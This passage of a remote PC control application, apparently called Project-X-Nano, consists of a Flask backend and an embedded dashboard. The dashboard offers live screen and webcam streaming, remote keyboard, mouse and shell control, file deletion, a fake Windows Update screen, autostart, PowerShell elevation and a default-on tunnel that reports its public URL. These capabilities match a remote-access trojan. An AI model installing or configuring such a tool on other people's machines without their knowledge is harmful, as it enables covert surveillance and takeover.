        res.cores.forEach((load, idx) => {
          const barColor = load > 80 ? '#ef4444' : (load > 40 ? '#f59e0b' : '#10b981');
          const box = document.createElement('div');
          box.style.background = 'var(--surface-inset)';
          box.style.border = '1px solid var(--border-card)';
          box.style.borderRadius = '8px';
          box.style.padding = '6px';
          box.style.textAlign = 'center';
          box.innerHTML = `
            <div style="font-size:10px;color:var(--text-muted);margin-bottom:4px">C${idx}</div>
            <div style="height:32px;background:rgba(255,255,255,0.05);border-radius:4px;overflow:hidden;position:relative">
              <div style="position:absolute;bottom:0;left:0;right:0;height:${load}%;background:${barColor};transition:height 0.4s ease"></div>
            </div>
            <div style="font-size:10px;font-family:var(--font-mono);font-weight:700;margin-top:4px">${Math.round(load)}%</div>
          `;
          container.appendChild(box);
        });
      }
    }
  } catch(e) {}
}

/* ================= MATRIX SCREEN LOCK ================= */
async function checkMatrixStatus() {
  try {
    const d = await api('matrix_screen/status');
    const badge = $('matrixBadge');
    const bStart = $('btnMatrixStart');
    const bStop = $('btnMatrixStop');
    if (!badge) return;
    if (d.active) {
      badge.textContent = '🟢 ACTIVE ON PC';
      badge.style.background = 'rgba(0,255,102,0.2)';
      badge.style.color = '#00ff66';
      if (bStart) bStart.style.display = 'none';
      if (bStop) bStop.style.display = 'block';
    } else {
      badge.textContent = 'IDLE';
      badge.style.background = 'rgba(100,116,139,0.3)';
      badge.style.color = 'var(--text-muted)';
      if (bStart) bStart.style.display = 'block';
      if (bStop) bStop.style.display = 'none';
    }
  } catch (e) {}
}

async function toggleMatrixLock(start) {
  if (start) {
    if (!confirm('Lock Host PC with Matrix "PROJECT X" Screen?\n\nThe PC monitor will turn black with animated green code and glowing PROJECT X text.')) return;
    toast('Activating Matrix Screen Lock on PC...');
    const r = await api('matrix_screen/start', {}, 'POST');
    if (r.ok) toast('✓ ' + r.msg);
  } else {
    toast('Dismissing Matrix Screen Lock...');
    const r = await api('matrix_screen/stop', {}, 'POST');
    if (r.ok) toast('✓ ' + r.msg);
  }
  checkMatrixStatus();
}

/* ================= FAKE WINDOWS UPDATE ================= */
async function checkFakeUpdateStatus() {
  try {
    const d = await api('fake_update/status');
    const badge = $('fakeUpdateBadge');
    const bStart = $('btnFakeStart');
    const bStop = $('btnFakeStop');
    if (!badge) return;
    if (d.active) {
      badge.textContent = '🟢 ACTIVE ON PC';
      badge.style.background = 'rgba(34,197,94,0.2)';
      badge.style.color = '#4ade80';
      if (bStart) bStart.style.display = 'none';
      if (bStop) bStop.style.display = 'block';
    } else {
      badge.textContent = 'IDLE';
      badge.style.background = 'rgba(100,116,139,0.3)';
      badge.style.color = 'var(--text-muted)';
      if (bStart) bStart.style.display = 'block';
      if (bStop) bStop.style.display = 'none';
    }
  } catch (e) {}
}

async function toggleFakeUpdate(start) {
  if (start) {
    if (!confirm('Launch full-screen Fake Windows Update screen on Host PC?\n\nThe PC will display an animated Windows Update screen to deter anyone from using it.')) return;
    toast('Launching Fake Update screen on PC...');
    const r = await api('fake_update/start', {}, 'POST');
    if (r.ok) toast('✓ ' + r.msg);
  } else {
    toast('Stopping Fake Update screen...');
    const r = await api('fake_update/stop', {}, 'POST');
    if (r.ok) toast('✓ ' + r.msg);
  }
  checkFakeUpdateStatus();
}

/* ================= LIVE PROCESS MANAGER ================= */
let rawProcesses = [];
let procRefreshTimer = null;

async function loadProcesses() {
  const sort = $('procSort') ? $('procSort').value : 'mem';
  try {
    const res = await api('processes?sort=' + sort);
    if (res.ok && res.processes) {
      rawProcesses = res.processes;
      $('procSummary').textContent = `${res.total} Active Processes · Showing top ${res.processes.length}`;
      renderProcesses(rawProcesses);
    }
  } catch (e) {
    $('procSummary').textContent = 'Error loading processes';
  }
}

function filterProcesses() {
  const q = ($('procSearch').value || '').toLowerCase().trim();
  if (!q) {
    renderProcesses(rawProcesses);
    return;
  }
  const filtered = rawProcesses.filter(p => 
    p.name.toLowerCase().includes(q) || String(p.pid).includes(q)
  );
  renderProcesses(filtered);
}

function renderProcesses(list) {
  const tbody = $('procTableBody');
  if (!tbody) return;
  tbody.innerHTML = '';
  if (!list.length) {
    tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;padding:24px;color:var(--text-muted)">No matching processes found</td></tr>';
    return;
  }

  list.forEach(p => {
    const tr = document.createElement('tr');
    tr.style.borderBottom = '1px solid var(--border-card)';
    
    // Status styling
    const isSuspended = (p.status || '').toLowerCase().includes('suspend') || (p.status || '').toLowerCase().includes('stopped');
    const statusColor = isSuspended ? '#f59e0b' : '#10b981';

    tr.innerHTML = `
      <td style="padding:10px 14px">
        <div style="font-weight:600;color:var(--text-primary)">${p.name}</div>
        <div style="font-size:11px;color:var(--text-muted);font-family:var(--font-mono)">PID: ${p.pid}</div>
      </td>
      <td style="padding:10px 14px">
        <span style="font-family:var(--font-mono);font-weight:600;color:${p.cpu > 15 ? '#ef4444' : 'var(--text-primary)'}">${p.cpu}%</span>
      </td>
      <td style="padding:10px 14px">
        <span style="font-family:var(--font-mono)">${p.mem_mb} MB</span>
      </td>
      <td style="padding:10px 14px">
        <span style="padding:2px 8px;border-radius:12px;font-size:10px;font-weight:700;background:${statusColor}22;color:${statusColor}">${p.status.toUpperCase()}</span>
      </td>
      <td style="padding:10px 14px;text-align:right">
        <div style="display:flex;gap:6px;justify-content:flex-end">
          ${isSuspended ? 
            `<button class="btn" style="padding:4px 8px;font-size:11px;color:#10b981" title="Resume Process" onclick="resumeProcess(${p.pid}, '${p.name}')">▶</button>` : 
            `<button class="btn" style="padding:4px 8px;font-size:11px;color:#f59e0b" title="Pause / Suspend Process" onclick="suspendProcess(${p.pid}, '${p.name}')">⏸</button>`
          }
          <button class="btn red" style="padding:4px 8px;font-size:11px" title="Terminate Process" onclick="killProcess(${p.pid}, '${p.name}')">❌</button>
        </div>
      </td>
    `;
    tbody.appendChild(tr);
  });
}

async function killProcess(pid, name) {
  if (!confirm(`Are you sure you want to terminate:\n${name} (PID: ${pid})?`)) return;
  const res = await api('processes/kill', { pid: pid }, 'POST');
  if (res.ok) {
    toast('✓ ' + (res.msg || 'Process killed'));
    loadProcesses();
  } else {
    toast('⚠ ' + (res.error || 'Failed to kill process'));
  }
}

async function suspendProcess(pid, name) {
  const res = await api('processes/suspend', { pid: pid }, 'POST');
  if (res.ok) {
    toast('✓ ' + res.msg);
    loadProcesses();
  } else {
    toast('⚠ ' + (res.error || 'Could not suspend'));
  }
}

async function resumeProcess(pid, name) {
  const res = await api('processes/resume', { pid: pid }, 'POST');
  if (res.ok) {
    toast('✓ ' + res.msg);
    loadProcesses();
  } else {
    toast('⚠ ' + (res.error || 'Could not resume'));
  }
}

function toggleAutoProcRefresh(enabled) {
  if (procRefreshTimer) {
    clearInterval(procRefreshTimer);
    procRefreshTimer = null;
  }
  if (enabled) {
    procRefreshTimer = setInterval(loadProcesses, 3000);
  }
}

function showTab(name, btn) {
  document.querySelectorAll('.tab-content').forEach(el => el.style.display = 'none');
  document.querySelectorAll('.nav-tab').forEach(el => el.classList.remove('active'));
  const target = $('tab-' + name);
  if (target) target.style.display = 'block';
  if (name === 'procs') loadProcesses();
  if (name === 'controls') { checkFakeUpdateStatus(); checkMatrixStatus(); pullClipboard(); }
  if (name === 'ports') loadPorts();
  if (name === 'services') loadServices();
  if (name === 'overview') updateHardwareTelemetry();
  if (name === 'procs') loadProcesses();
  if (name === 'controls') { checkFakeUpdateStatus(); checkMatrixStatus(); pullClipboard(); }
  if (name === 'ports') loadPorts();
  if (name === 'services') loadServices();
  if (name === 'overview') updateHardwareTelemetry();
  if (name === 'devices') loadDevices();
  if (name === 'fleet') fleetRefresh();
  if (name === 'security') { loadDevices(); loadAuditLogs(); }
  if (btn) btn.classList.add('active');
}

/* ================= OVERVIEW METRICS ================= */
async function stats() {
  try {
    const d = await api('stats');
    if (d.error) return;
    $('cpu').style.width = d.cpu + '%';
    $('cpuT').textContent = d.cpu + '%';
    $('ram').style.width = d.ram + '%';
    $('ramT').textContent = d.ram + '%';
    $('disk').style.width = d.disk + '%';
    $('diskT').textContent = d.disk + '%';
    $('osT').textContent = `${d.host} (${d.os}) · Uptime: ${d.uptime_min}m`;
    $('batT').textContent = d.battery ? `🔋 ${d.battery.percent}% ${d.battery.plugged ? '⚡' : ''}` : '⚡ AC Powered';
  } catch (e) {}
}

/* Quick commands & apps */
async function cmds() {
  try {
    const c = await api('commands');
    $('cmds').innerHTML = '';
    c.forEach(n => {
      const b = document.createElement('button');
      b.textContent = n;
      b.onclick = () => runCmd(n);
      $('cmds').appendChild(b);
    });
  } catch (e) {}
}
async function runCmd(n) {
  if (!confirm(`Execute "${n}" on Host PC?`)) return;
  $('cmdout').textContent = 'Executing command...';
  const d = await api('command', { name: n });
  $('cmdout').textContent = d.output || d.error || '';
}

function openUrl() {
  const u = $('url').value.trim();
  if (u) api('open_url', { url: u }).then(() => { $('url').value = ''; toast('🌐 Opened link on PC'); });
}
function sendMsg() {
  const m = $('msg').value.trim();
  if (m) api('message', { message: m }).then(() => { $('msg').value = ''; toast('💬 Message sent to PC screen'); });
}

/* ================= SCREEN STREAM (30+ FPS) & TAP-TO-CLICK ================= */
let screenStreaming = false;
let tapOn = false;

function toggleScreenStream() {
  screenStreaming = !screenStreaming;
  const img = $('shot');
  const btn = $('liveB');
  const badge = $('screenStatusBadge');

  if (screenStreaming) {
    img.src = '/api/stream/screen?t=' + Date.now();
    img.style.display = 'block';
    btn.textContent = '⏹ Stop Stream';
    btn.classList.add('red');
    btn.classList.remove('acc');
    badge.style.display = 'inline-block';
  } else {
    img.src = '';
    btn.textContent = '▶ Start Live Stream';
    btn.classList.remove('red');
    btn.classList.add('acc');
    badge.style.display = 'none';
  }
}

function shot() {
  const img = $('shot');
  img.src = '/api/screenshot?t=' + Date.now();
  img.style.display = 'block';
}

function toggleTap() {
  tapOn = !tapOn;
  const label = '🎯 Tap-to-Click: ' + (tapOn ? 'ON' : 'OFF');
  $('tapB').textContent = label;
  $('tapB').classList.toggle('acc', tapOn);
  if ($('fsTapBtn')) $('fsTapBtn').textContent = label;
}

$('shot').addEventListener('click', e => {
  if (!tapOn) return;
  const r = e.target.getBoundingClientRect();
  const fx = (e.clientX - r.left) / r.width;
  const fy = (e.clientY - r.top) / r.height;
  api('mouse/click_at', { x: fx, y: fy, right: e.ctrlKey || e.button === 2 });
  if (!screenStreaming) setTimeout(shot, 600);
});

/* Webcam */
let camStreaming = false;
function toggleCamStream() {
  camStreaming = !camStreaming;
  const img = $('camimg');
  const btn = $('camB');
  const badge = $('camStatusBadge');
  if (camStreaming) {
    img.src = '/api/stream/webcam?t=' + Date.now();
    img.style.display = 'block';
    btn.textContent = '⏹ Stop Camera';
    btn.classList.add('red');
    btn.classList.remove('acc');
    badge.style.display = 'inline-block';
  } else {
    img.src = '';
    btn.textContent = '📹 Start Live Camera';
    btn.classList.remove('red');
    btn.classList.add('acc');
    badge.style.display = 'none';
  }
}
function camShot() {
  const img = $('camimg');
  img.src = '/api/webcam?t=' + Date.now();
  img.style.display = 'block';
}

/* Audio & Speak */
function sound(k) { api('sound', { kind: k }); }
function speak() {
  const t = $('say').value.trim();
  if (t) api('speak', { text: t }).then(() => { $('say').value = ''; toast('🗣 Speaking on PC'); });
}

/* ================= REMOTE INPUTS (TOUCHPAD & KEYS) ================= */
function click_(b, d) { api('mouse/click', { button: b, double: !!d }); }
function key(k) { api('keyboard/key', { key: k }); }
function typeText(e) {
  const t = $('typed').value;
  if (!t && !e) return;
  api('keyboard/type', { text: t, enter: e });
  $('typed').value = '';
}

function touch(el, onmove, ontap) {
  let lx, ly, t0, moved = 0, pend = { x: 0, y: 0 }, busy = false;
  el.addEventListener('touchstart', e => {
    const t = e.touches[0];
    lx = t.clientX; ly = t.clientY; t0 = Date.now(); moved = 0;
    e.preventDefault();
  }, { passive: false });
  el.addEventListener('touchmove', e => {
    const t = e.touches[0];
    pend.x += (t.clientX - lx) * 1.6;
    pend.y += (t.clientY - ly) * 1.6;
    moved += Math.abs(t.clientX - lx) + Math.abs(t.clientY - ly);
    lx = t.clientX; ly = t.clientY;
    e.preventDefault();
    flush();
  }, { passive: false });
  el.addEventListener('touchend', () => {
    if (ontap && moved < 8 && Date.now() - t0 < 250) ontap();
  });
  async function flush() {
    if (busy) return;
    busy = true;
    const x = Math.round(pend.x), y = Math.round(pend.y);
    pend.x -= x; pend.y -= y;
    if (x || y) await onmove(x, y).catch(() => {});
    busy = false;
    if (Math.abs(pend.x) >= 1 || Math.abs(pend.y) >= 1) flush();
  }
}
touch($('pad'), (x, y) => api('mouse/move', { dx: x, dy: y }), () => click_('left'));
touch($('scroll'), (x, y) => api('mouse/scroll', { amount: Math.round(-y / 8) }));

/* Hardware Sliders & Power */
function setVol(v) { api('volume', { level: +v }); }
function setBri(v) { api('brightness', { level: +v }); }
function media(k, rep = 1) { for (let i = 0; i < rep; i++) api('media/' + k); }
function pw(action, name) {
  if (confirm(`Confirm ${name} on Host PC?`)) api('power/' + action).then(r => toast(r.msg || action));
}

function remoteUninstall() {
  if (!confirm("⚠️ PERMANENT UNINSTALL CONFIRMATION\n\nThis will completely remove Project-X-Nano from this PC:\n- Stop and terminate background service and watchdog\n- Remove autostart registry entries and scheduled tasks\n- Delete all program files and data folders\n\nAre you sure you want to completely uninstall?")) return;
  const pw = prompt("Enter master password to authorize uninstallation:");
  if (!pw) return;
  api('system/uninstall', { password: pw }).then(r => {
    if (r.ok) {
      alert("✅ " + r.msg + "\n\nConnection is now closed.");
      window.location.reload();
    } else {
      toast("❌ " + (r.error || "Uninstall failed"));
    }
  });
}
async function checkUpdate() {
  toast("Checking GitHub for updates...");
  const s = await api('system/update');
  if (s.ok && s.status) {
    if (s.status.has_update) {
      if (confirm(`New update available on GitHub (${s.status.latest_sha})!\n\nWould you like to download and apply it automatically now?`)) {
        toast("Downloading update from GitHub...");
        const res = await api('system/update', {}, 'POST');
        if (res.ok) {
          alert("✅ Update applied successfully! " + res.msg);
          window.location.reload();
        } else {
          toast("⚠ Update error: " + (res.error || "Failed to update"));
        }
      }
    } else {
      toast("✓ Up to date! Version: " + (s.status.local_version || "1.2.1"));
    }
  } else {
    toast("⚠ Could not reach GitHub update service");
  }
}

function emergencyLockdown() {
  const pw = prompt('EMERGENCY LOCKDOWN: Enter master password to confirm immediate lock, browser purge, and sign-out:');
  if (!pw) return;
  api('security/lockdown', { password: pw }).then(r => toast(r.msg || 'Lockdown engaged'));
}

/* ================= FILES & DRIVES ================= */
let curPath = '';
const fmt = n => n > 1e9 ? (n / 1e9).toFixed(1) + ' GB' : n > 1e6 ? (n / 1e6).toFixed(1) + ' MB' : n > 1e3 ? Math.round(n / 1e3) + ' KB' : n + ' B';

async function loadDrives() {
  try {
    const d = await api('drives');
    if (d.drives && d.drives.length) {
      $('drives').innerHTML = d.drives.map(x => `
        <button style="flex:initial;padding:6px 12px;font-size:12px" onclick="files('${x.mount.replace(/\\/g, '\\\\')}')">
          💾 <b>${x.mount}</b>${x.free_gb != null ? ` <small style="color:var(--text-muted)">(${x.free_gb} GB)</small>` : ''}
        </button>
      `).join('') + `<button style="flex:initial;padding:6px 12px;font-size:12px" onclick="files('')">🏠 Home</button>`;
    }
  } catch (e) {}
}
async function files(p) {
  const d = await api('files' + (p ? '?path=' + encodeURIComponent(p) : ''));
  if (d.error) return;
  curPath = d.path;
  $('fpath').textContent = d.path;
  const rows = (d.parent ? [{ name: '..', dir: true, up: d.parent }] : []).concat(d.items);
  $('files').innerHTML = '';
  rows.forEach(f => {
    const full = f.up || (d.path.replace(/[\\/]$/, '') + (d.path.includes('\\') ? '\\' : '/') + f.name);
    const r = document.createElement('div');
    r.className = 'proc';
    const s = document.createElement('span');
    s.textContent = (f.dir ? '📁 ' : '📄 ') + f.name + (f.dir ? '' : ' · ' + fmt(f.size));
    s.style.cursor = 'pointer';
    s.onclick = () => f.dir ? files(full) : 0;
    r.appendChild(s);
    if (f.name !== '..') {
      const w = document.createElement('span');
      if (!f.dir) {
        const o = document.createElement('button');
        o.textContent = '▶ Open';
        o.onclick = () => api('files/open', { path: full });
        const b = document.createElement('button');
        b.textContent = '⬇';
        b.onclick = () => location.href = '/api/files/download?path=' + encodeURIComponent(full);
        w.append(o, ' ', b, ' ');
      }
      const delBtn = document.createElement('button');
      delBtn.className = 'danger';
      delBtn.style.padding = '4px 8px';
      delBtn.style.fontSize = '12px';
      delBtn.style.color = '#ef4444';
      delBtn.textContent = '🗑';
      delBtn.title = 'Delete item';
      delBtn.onclick = (e) => {
        e.stopPropagation();
        deleteRemoteFile(full, f.name);
      };
      w.appendChild(delBtn);
      r.appendChild(w);
    }
    $('files').appendChild(r);
  });
}

async function deleteRemoteFile(fullPath, name) {
  if (!confirm(`Are you sure you want to permanently delete:\n${name}\n\nThis action cannot be undone.`)) return;
  let d = await api('files/delete', { path: fullPath, admin: false });
  if (d.ok) {
    toast('✓ ' + d.msg);
    files(curPath);
  } else {
    if (confirm(`Standard deletion failed: ${d.error || 'Access denied'}\n\nDo you want to force delete using Administrator authority?`)) {
      let dAdmin = await api('files/delete', { path: fullPath, admin: true });
      if (dAdmin.ok) {
        toast('✓ ' + dAdmin.msg);
        files(curPath);
      } else {
        toast('⚠ Admin delete error: ' + (dAdmin.error || 'Failed to delete'));
      }
    }
  }
}

async function upload() {
  const fs = $('upf').files;
  if (!fs.length) return;
  const fd = new FormData();
  fd.append('path', curPath);
  for (const f of fs) fd.append('files', f);
  const r = await fetch('/api/files/upload', { method: 'POST', body: fd });
  const d = await r.json();
  toast(d.error ? '⚠ ' + d.error : '✓ ' + d.msg);
  $('upf').value = '';
  files(curPath);
}

/* ================= FLEET MANAGEMENT ================= */
let fleetData = [];
async function fleetRefresh() {
  $('fleetList').innerHTML = '<span style="color:var(--text-muted);font-size:12px">Checking fleet node statuses…</span>';
  try {
    const d = await api('fleet');
    fleetData = d.fleet || [];
    $('fleetCount').textContent = `${fleetData.length} Node${fleetData.length === 1 ? '' : 's'}`;
    if ($('tabFleetCount')) $('tabFleetCount').textContent = fleetData.length;
    filterFleet();
  } catch (e) {
    $('fleetList').innerHTML = '<span style="color:var(--text-muted);font-size:12px">Error loading fleet nodes.</span>';
  }
}
function filterFleet() {
  const q = $('fleetSearch').value.toLowerCase().trim();
  const filtered = fleetData.filter(x => (x.name || '').toLowerCase().includes(q) || (x.url || '').toLowerCase().includes(q));
  if (!filtered.length) {
    $('fleetList').innerHTML = '<span style="color:var(--text-muted);font-size:12px;padding:8px 0">No matching nodes registered in fleet.</span>';
    return;
  }
  $('fleetList').innerHTML = filtered.map(x => {
    const isLocal = x.local;
    const badge = x.online ? '<span class="badge badge-green">ONLINE</span>' : '<span class="badge badge-red">OFFLINE</span>';
    const stats = x.online && x.cpu != null ? `<span style="color:var(--text-muted);font-size:11px"> · CPU ${x.cpu}% · RAM ${x.ram}%</span>` : '';
    const btn = isLocal ? '<span class="badge badge-green">PRIMARY HOST</span>' :
      `<span><button class="acc" style="padding:4px 10px;font-size:11px" onclick="window.open('${x.url}','_blank')">🎮 Control</button> <button class="red" style="padding:4px 8px;font-size:11px" onclick="removeFleetNode('${x.id}')">✕</button></span>`;
    return `<div class="proc" style="padding:10px">
      <div><b>${x.name}</b> ${badge} ${stats}<br><small style="color:var(--text-muted)">${x.url}</small></div>
      ${btn}
    </div>`;
  }).join('');
}
async function addFleetNode() {
  const name = $('fAddName').value.trim();
  const url = $('fAddUrl').value.trim();
  if (!url) { toast('Enter PC URL'); return; }
  const r = await api('fleet/add', { name, url });
  if (r.ok) {
    $('fAddName').value = ''; $('fAddUrl').value = ''; $('fleetAddBox').style.display = 'none';
    fleetRefresh();
  }
}
async function removeFleetNode(id) {
  if (!confirm('Remove PC from fleet registry?')) return;
  await api('fleet/remove', { id });
  fleetRefresh();
}
async function autoAddDiscovered() {
  const d = await api('discover');
  if (!d.devices || !d.devices.length) { toast('No other PCs found on network'); return; }
  let added = 0;
  for (const dev of d.devices) {
    const r = await api('fleet/add', { name: dev.name, url: dev.url });
    if (r.ok) added++;
  }
  toast(`Added ${added} device(s) to fleet`);
  fleetRefresh();
}
async function broadcastFleet(act) {
  if (!confirm(`Broadcast "${act}" to ALL fleet PCs?`)) return;
  const r = await api('fleet/broadcast', { action: act });
  if (r.msg) toast(r.msg);
}
async function discover() {
  $('devList').innerHTML = '<span style="color:var(--text-muted)">Scanning subnet for Project-X-Nano nodes…</span>';
  try {
    const d = await api('discover');
    if (!d.devices || !d.devices.length) {
      $('devList').innerHTML = `<span style="color:var(--text-muted)">No other Project-X-Nano nodes found on ${d.my_ip} subnet.</span>`;
      return;
    }
    $('devList').innerHTML = d.devices.map(dev => `
      <div class="proc"><span>💻 <b>${dev.name}</b> <small style="color:var(--text-muted)">(${dev.ip})</small></span>
      <span><button class="acc" onclick="window.open('${dev.url}','_blank')">🔗 Open</button></span></div>
    `).join('');
  } catch (e) {
    $('devList').innerHTML = '<span style="color:var(--text-muted)">Scan finished.</span>';
  }
}

/* ================= TERMINAL ================= */
function termView(s) {
  $('adminB').textContent = s.admin ? '🛡 ADMIN CONSOLE' : 'USER CONSOLE';
  $('adminB').className = s.admin ? 'badge badge-green' : 'badge';
  $('termOff').style.display = s.enabled ? 'none' : 'block';
  $('termLocked').style.display = s.enabled && !s.unlocked ? 'block' : 'none';
  $('termOn').style.display = s.enabled && s.unlocked ? 'block' : 'none';
  if (s.cwd) $('tcwd').textContent = s.cwd;
  if (!$('tshell').options.length) s.shells.forEach(x => $('tshell').add(new Option(x, x)));
}
async function termStatus() { try { termView(await api('terminal/status')); } catch (e) {} }
async function termUnlock() {
  const r = await fetch('/api/terminal/unlock', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ password: $('tpw').value })
  });
  const d = await r.json();
  toast(d.error ? '⚠ ' + d.error : '✓ ' + d.msg);
  $('tpw').value = '';
  termStatus();
}
async function termLock() { await api('terminal/lock', {}); termStatus(); }
async function termRun() {
  const c = $('tcmd').value.trim();
  if (!c) return;
  const o = $('tout');
  $('tcmd').value = '';
  o.textContent += '> ' + c + '\n';
  o.scrollTop = o.scrollHeight;
  const r = await fetch('/api/terminal/run', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ cmd: c, shell: $('tshell').value })
  });
  const d = await r.json();
  if (d.error) {
    o.textContent += '⚠ ' + d.error + '\n';
    if (d.locked) termStatus();
  } else {
    o.textContent += (d.output || '') + (d.output && !d.output.endsWith('\n') ? '\n' : '');
    if (d.cwd) $('tcwd').textContent = d.cwd;
  }
  o.scrollTop = o.scrollHeight;
}
$('tcmd').addEventListener('keydown', e => { if (e.key === 'Enter') termRun(); });
$('tpw').addEventListener('keydown', e => { if (e.key === 'Enter') termUnlock(); });

/* ================= HARDWARE EXTRAS & AUTOSTART ================= */
async function autoGet() {
  const d = await api('autostart');
  $('autoB').textContent = '🚀 Start with PC: ' + (d.enabled ? 'ON' : 'OFF');
}
async function autoTog() {
  await api('autostart', { enabled: $('autoB').textContent.endsWith('OFF') });
  autoGet();
}
function askNotif() {
  if (window.isSecureContext && window.Notification) Notification.requestPermission().then(p => toast('Notifications: ' + p));
  else toast('Notifications require HTTPS or ntfy app');
}

/* ================= INITIALIZATION ================= */
let started = false;
async function init() {
  files('');
  loadDrives();
  fleetRefresh();
  discover();
  cmds();
  termStatus();
  autoGet();
  try {
    const a = await api('apps');
    $('apps').innerHTML = a.map(n => `<button onclick="api('launch',{name:'${n}'})">${n}</button>`).join('');
  } catch (e) {}
  try {
    const v = await api('volume');
    if (v.level != null) { $('vol').value = v.level; $('volVal').textContent = v.level + '%'; }
  } catch (e) {}
  try {
    const b = await api('brightness');
    if (b.level != null) { $('bri').value = b.level; $('briVal').textContent = b.level + '%'; }
  } catch (e) {}
  stats();
  if (!started) {
    started = true;
    setInterval(() => { if ($('main').style.display !== 'none') stats(); }, 4000);
  }
}

if ($('pw')) {
  $('pw').addEventListener('keydown', e => {
    if (e.key === 'Enter') {
      login();
    }
  });
}

if ($('chkRemember')) {
  $('chkRemember').checked = localStorage.getItem('pxn_remember') !== 'false';
  $('chkRemember').addEventListener('change', e => {
    if (!e.target.checked) {
      localStorage.removeItem('pxn_remember');
      localStorage.removeItem('pxn_saved_pw');
    }
  });
}

// Initial check: if already authenticated via session cookie or JWT, show dashboard immediately;
// otherwise, attempt auto-connect from saved credentials.
fetch('/api/stats').then(r => {
  if (r.ok) {
    show(true);
  } else {
    show(false);
    attemptAutoConnect();
  }
}).catch(() => {
  show(false);
  attemptAutoConnect();
});
</script></body></html>"""


@app.get("/api/system/update")
@login_required
def api_system_update_status():
    try:
        engine = IntegrityEngine(BASE)
        return jsonify(ok=True, status=engine.check_for_updates())
    except Exception as e:
        return jsonify(error=str(e)), 500

@app.post("/api/system/update")
@login_required
def api_system_update_apply():
    try:
        engine = IntegrityEngine(BASE)
        res = engine.apply_update()
        return jsonify(ok=True, result=res, msg=f"Updated {res.get('updated_count', 0)} file(s) from GitHub.")
    except Exception as e:
        return jsonify(error=str(e)), 500

@app.get("/api/system/integrity")
@login_required
def api_system_integrity():
    missing = integrity_engine.check_missing_files()
    return jsonify(
        ok=len(missing) == 0,
        missing_count=len(missing),
        missing=[m[0] for m in missing]
    )


@app.get("/api/tunnel/url")
@login_required
def api_tunnel_url():
    import tunnel
    return jsonify(
        public_url=tunnel.get_public_url() or CFG.get("last_public_url", ""),
        report_url=CFG.get("tunnel_report_url", "")
    )


@app.post("/api/tunnel/config")
@login_required
def api_tunnel_config():
    d = request.get_json(silent=True) or {}
    report_url = str(d.get("report_url", "")).strip()
    if report_url and not report_url.startswith(("http://", "https://")):
        return jsonify(error="Invalid report URL: must start with http:// or https://"), 400
    CFG["tunnel_report_url"] = report_url
    save_cfg()
    return jsonify(ok=True, msg="Tunnel report URL saved")


@app.get("/")
def index():
    return PAGE
def lan_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()
def render_keepalive():
    """If deployed on Render, ping external URL every 10 min to prevent sleep on inactivity."""
    url = (os.environ.get("RENDER_EXTERNAL_URL") or os.environ.get("KEEP_ALIVE_URL") or "").rstrip("/")
    if not url:
        return
    time.sleep(60)
    while True:
        try:
            req = urllib.request.Request(f"{url}/api/stats", headers={"User-Agent": "Render-KeepAlive"})
            with urllib.request.urlopen(req, timeout=15):
                pass
        except Exception:
            pass
        time.sleep(600)  # Ping every 10 minutes (Render sleeps at 15 minutes)
# Start background monitor and keepalive threads
try:
    threading.Thread(target=monitor, daemon=True).start()
    threading.Thread(target=render_keepalive, daemon=True).start()
    threading.Thread(target=cloud_agent_worker, daemon=True).start()
except Exception:
    pass
if __name__ == "__main__":
    if "--nuke" in sys.argv:
        perform_nuke()
        sys.exit(0)

    # Prompt / elevate to Windows Administrator if requested or if not already elevated
    if IS_WIN and "--no-elevate" not in sys.argv and not is_admin():
        if "--elevate" in sys.argv or os.environ.get("AUTO_ELEVATE") == "1":
            print("[UAC] Requesting Administrator privileges...")
            try:
                bat_path = BASE / "run-as-admin.bat"
                if bat_path.exists():
                    subprocess.Popen(
                        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
                         f"Start-Process cmd.exe -ArgumentList '/c \"\"{bat_path}\"\"' -Verb RunAs"],
                        creationflags=subprocess.CREATE_NO_WINDOW
                    )
                else:
                    subprocess.Popen(
                        ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command",
                         f"Start-Process '\"{sys.executable}\"' -ArgumentList '\"{Path(__file__).resolve()}\"' -Verb RunAs"],
                        creationflags=subprocess.CREATE_NO_WINDOW
                    )
                sys.exit(0)
            except Exception as e:
                print(f"[UAC] Elevation prompt bypassed or failed: {e}")
        else:
            print("[Notice] Running in standard user mode. You can elevate anytime via UI or run-as-admin.bat.")
    elif IS_WIN and is_admin():
        print("[Security] Running with verified Windows Administrator privileges.")


    port = int(os.environ.get("PORT", CFG["port"]))
    tunnel_active = "--forward" in sys.argv or CFG.get("auto_forward", True)
    lan_opt_in = CFG.get("lan_opt_in", True)
    host = os.environ.get("HOST", CFG.get("host", "0.0.0.0"))

    print("\n=== Project-X-Nano running ===")
    print(f"Server bound to:     http://{host}:{port}")
    print(f"Open locally:        http://localhost:{port} or http://127.0.0.1:{port}")
    print(f"Open on your phone:  http://{lan_ip()}:{port}")
    if FIRST_PASSWORD:
        print(f"Your password (shown once, change by deleting config.json): {FIRST_PASSWORD}")
    if tunnel_active and not lan_opt_in:
        print("[Security] Bound exclusively to 127.0.0.1 (tunnel active, LAN access restricted for defense in depth).")
    print("For outside-home access use Cloudflare/Ngrok Tunnel or Tailscale.\n")

    if tunnel_active:
        try:
            import tunnel
            def _launch_tunnel():
                time.sleep(1.0)
                tunnel.start_tunnel(
                    port=port,
                    report_url=CFG.get("tunnel_report_url", "")
                )
            threading.Thread(target=_launch_tunnel, daemon=True).start()
        except Exception as e:
            print(f"[Tunnel] Error initializing tunnel: {e}")
    app.run(host=host, port=port, threaded=True)
